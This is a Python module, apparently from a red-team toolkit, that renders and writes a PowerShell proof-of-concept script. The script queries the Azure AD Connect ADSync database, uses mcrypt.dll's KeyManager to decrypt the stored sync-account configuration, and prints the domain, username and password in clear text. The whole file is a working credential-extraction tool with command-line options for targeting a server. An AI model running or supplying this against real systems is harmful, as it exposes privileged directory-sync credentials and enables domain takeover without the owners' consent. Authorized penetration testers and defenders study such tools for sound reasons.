"""AD Connect credential-extraction script rendering and file output.

Single home for the ``mcrypt.dll`` key-manager PowerShell template and its
defaults. The interactive ``adgetpass`` command and the unattended
``adgetpass_headless`` addon both render through this module.

Usage:
    python3 -m modules.adconnect --server dc01 --instance-id GUID --entropy GUID
"""

from __future__ import annotations

import argparse
import sys
from pathlib import Path

DEFAULT_ADSYNC_DATABASE = "ADSync"
DEFAULT_ADSYNC_KEY_ID = "1"
DEFAULT_ADSYNC_DLL_PATH = "C:\\Program Files\\Microsoft Azure AD Sync\\Bin\\mcrypt.dll"
DEFAULT_ADSYNC_CONFIG_LOGIN_DOMAIN = "forest-login-domain"
DEFAULT_ADSYNC_CONFIG_LOGIN_USER = "forest-login-user"
ADCONNECT_SCRIPT_RELATIVE_PATH = "sessions/adconnect.ps1"
REQUIRED_RENDER_FIELDS = ("server", "database", "key_id", "instance_id", "entropy", "dll_path")

ADSYNC_POWERSHELL_TEMPLATE = """Write-Host "AD Connect Sync Credential Extract POC (@_xpn_)`n"
$client = new-object System.Data.SqlClient.SqlConnection -ArgumentList "Server={server};Database={database};Trusted_Connection=true"
$client.Open()
$cmd = $client.CreateCommand()
$cmd.CommandText = "SELECT private_configuration_xml, encrypted_configuration FROM mms_management_agent WHERE ma_type = 'AD'"
$reader = $cmd.ExecuteReader()
$reader.Read() | Out-Null
$config = $reader.GetString(0)
$crypted = $reader.GetString(1)
$reader.Close()

add-type -path '{dll_path}'
$km = New-Object -TypeName Microsoft.DirectoryServices.MetadirectoryServices.Cryptography.KeyManager
$km.LoadKeySet([GUID]"{entropy}", [GUID]"{instance_id}", {key_id})
$key = $null
$km.GetActiveCredentialKey([ref]$key)
$key2 = $null
$km.GetKey(1, [ref]$key2)
$decrypted = $null
$key2.DecryptBase64ToString($crypted, [ref]$decrypted)

$domain = (select-xml -Content $config -XPath "//parameter[@name='{config1}']").Node.InnerText
$username = (select-xml -Content $config -XPath "//parameter[@name='{config2}']").Node.InnerText
$password = (select-xml -Content $decrypted -XPath "//attribute").Node.InnerText

Write-Host ("Domain: " + $domain)
Write-Host ("Username: " + $username)
Write-Host ("Password: " + $password)
"""


def render_script(
    *,
    server: str,
    instance_id: str,
    entropy: str,
    database: str = DEFAULT_ADSYNC_DATABASE,
    key_id: str = DEFAULT_ADSYNC_KEY_ID,
    dll_path: str = DEFAULT_ADSYNC_DLL_PATH,
    config1: str = DEFAULT_ADSYNC_CONFIG_LOGIN_DOMAIN,
    config2: str = DEFAULT_ADSYNC_CONFIG_LOGIN_USER,
) -> str:
    """Render the AD Connect credential-extraction PowerShell script.

    Args:
        server: SQL Server instance name.
        instance_id: AD Connect instance GUID.
        entropy: AD Connect entropy GUID.
        database: AD Connect SQL database name.
        key_id: Keyset identifier.
        dll_path: Path to ``mcrypt.dll`` on the target.
        config1: Configuration parameter holding the sync account domain.
        config2: Configuration parameter holding the sync account username.

    Returns:
        Rendered PowerShell source.
    """
    rendered = (
        ADSYNC_POWERSHELL_TEMPLATE.replace("{server}", server)
        .replace("{database}", database)
        .replace("{dll_path}", dll_path)
        .replace("{entropy}", entropy)
        .replace("{instance_id}", instance_id)
        .replace("{key_id}", key_id)
        .replace("{config1}", config1)
        .replace("{config2}", config2)
    )
    return rendered


def write_script(
    output: str | Path = ADCONNECT_SCRIPT_RELATIVE_PATH,
    *,
    server: str,
    instance_id: str,
    entropy: str,
    database: str = DEFAULT_ADSYNC_DATABASE,
    key_id: str = DEFAULT_ADSYNC_KEY_ID,
    dll_path: str = DEFAULT_ADSYNC_DLL_PATH,
    config1: str = DEFAULT_ADSYNC_CONFIG_LOGIN_DOMAIN,
    config2: str = DEFAULT_ADSYNC_CONFIG_LOGIN_USER,
) -> Path:
    """Write the rendered AD Connect script and return its path.

    Args:
        output: Destination path.
        server: SQL Server instance name.
        instance_id: AD Connect instance GUID.
        entropy: AD Connect entropy GUID.
        database: AD Connect SQL database name.
        key_id: Keyset identifier.
        dll_path: Path to ``mcrypt.dll`` on the target.
        config1: Configuration parameter holding the sync account domain.
        config2: Configuration parameter holding the sync account username.

    Returns:
        Path to the written script.

    Raises:
        ValueError: If any required rendered value is empty.
    """
    values = {
        "server": server,
        "database": database,
        "key_id": key_id,
        "instance_id": instance_id,
        "entropy": entropy,
        "dll_path": dll_path,
    }
    missing = [name for name in REQUIRED_RENDER_FIELDS if not str(values[name] or "").strip()]
    if missing:
        raise ValueError(f"missing required AD Connect value(s): {', '.join(missing)}")
    target = Path(output)
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(
        render_script(
            server=server,
            instance_id=instance_id,
            entropy=entropy,
            database=database,
            key_id=key_id,
            dll_path=dll_path,
            config1=config1,
            config2=config2,
        ),
        encoding="utf-8",
    )
    return target


def build_parser() -> argparse.ArgumentParser:
    """Return the CLI parser for the headless AD Connect generator.

    Returns:
        Configured argument parser.
    """
    parser = argparse.ArgumentParser(description="Render the AD Connect credential-extraction PowerShell script.")
    parser.add_argument("--server", required=True, help="SQL Server instance name (for example dc01).")
    parser.add_argument("--instance-id", required=True, help="AD Connect instance GUID.")
    parser.add_argument("--entropy", required=True, help="AD Connect entropy GUID.")
    parser.add_argument("--database", default=DEFAULT_ADSYNC_DATABASE, help="AD Connect SQL database name.")
    parser.add_argument("--keyset-id", default=DEFAULT_ADSYNC_KEY_ID, help="Keyset identifier.")
    parser.add_argument("--dll-path", default=DEFAULT_ADSYNC_DLL_PATH, help="Target path to mcrypt.dll.")
    parser.add_argument("--config1", default=DEFAULT_ADSYNC_CONFIG_LOGIN_DOMAIN, help="Domain parameter name.")
    parser.add_argument("--config2", default=DEFAULT_ADSYNC_CONFIG_LOGIN_USER, help="Username parameter name.")
    parser.add_argument("--output", default=ADCONNECT_SCRIPT_RELATIVE_PATH, help="Destination script path.")
    return parser


def main(argv: list[str] | None = None) -> int:
    """Run the headless AD Connect script generator.

    Args:
        argv: Optional argument vector.

    Returns:
        Process exit code.
    """
    args = build_parser().parse_args(argv)
    try:
        output = write_script(
            args.output,
            server=args.server,
            instance_id=args.instance_id,
            entropy=args.entropy,
            database=args.database,
            key_id=args.keyset_id,
            dll_path=args.dll_path,
            config1=args.config1,
            config2=args.config2,
        )
    except (OSError, ValueError) as error:
        print(f"[-] adconnect: {error}", file=sys.stderr)
        return 2
    print(f"[+] PowerShell script '{output}' has been created.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
